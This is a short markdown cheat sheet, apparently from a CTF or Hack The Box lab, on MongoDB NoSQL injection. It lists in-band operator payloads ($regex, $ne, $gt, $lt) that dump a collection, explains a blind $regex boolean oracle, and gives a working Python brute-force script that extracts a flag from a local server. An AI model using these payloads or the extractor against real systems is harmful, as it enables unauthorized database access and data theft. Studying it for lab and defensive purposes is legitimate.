# NoSQL Data Extraction (operators / $regex)

Script: `blind_mongo.py` (regex blind extractor in this folder).

---

## In-Band

A search field passes input into `db.col.find({name: <input>})`. Match everything to dump the collection:

```javascript
{ "name": {"$regex": ".*"} }
name[$ne]=doesntExist
name[$gt]=
name[$lt]=~        # ~ is the highest printable ASCII, so every name is "less"
```

MongoDB queries run against a single collection, so extraction is limited to that collection. There is no cross-table UNION like in SQLi.

---

## Blind (boolean oracle via $regex)

When the field we want is not returned (for example a tracking number), use the two-response difference as an oracle and anchor a regex to the known prefix:

```javascript
{ "trackingNum": {"$regex": "^.*"} }     // sanity: matches, note a unique string from the response
{ "trackingNum": {"$regex": "^3.*"} }    // first char is 3 if the record still comes back
{ "trackingNum": {"$regex": "^32.*"} }   // second char, keep going
{ "trackingNum": {"$regex": "^32A766$"} } // trailing $ confirms the full value
```

Pin the target with something unique from its response (a recipient name) so you stay on the same document while brute-forcing.

---

## Automating

The oracle returns True while the response still contains the target marker:

```python
import requests, json

def oracle(t):
    r = requests.post("http://127.0.0.1/index.php",
                      headers={"Content-Type": "application/json"},
                      data=json.dumps({"trackingNum": t}))
    return "bmdyy" in r.text

assert oracle("X") == False
assert oracle({"$regex": "^HTB{.*"}) == True

flag = "HTB{"
for _ in range(32):
    for c in "0123456789abcdef":
        if oracle({"$regex": "^" + flag + c}):
            flag += c
            break
flag += "}"
```

Restrict the charset to the known format (here `[0-9a-f]`) to cut the request count. See `blind_mongo.py` for a working version.
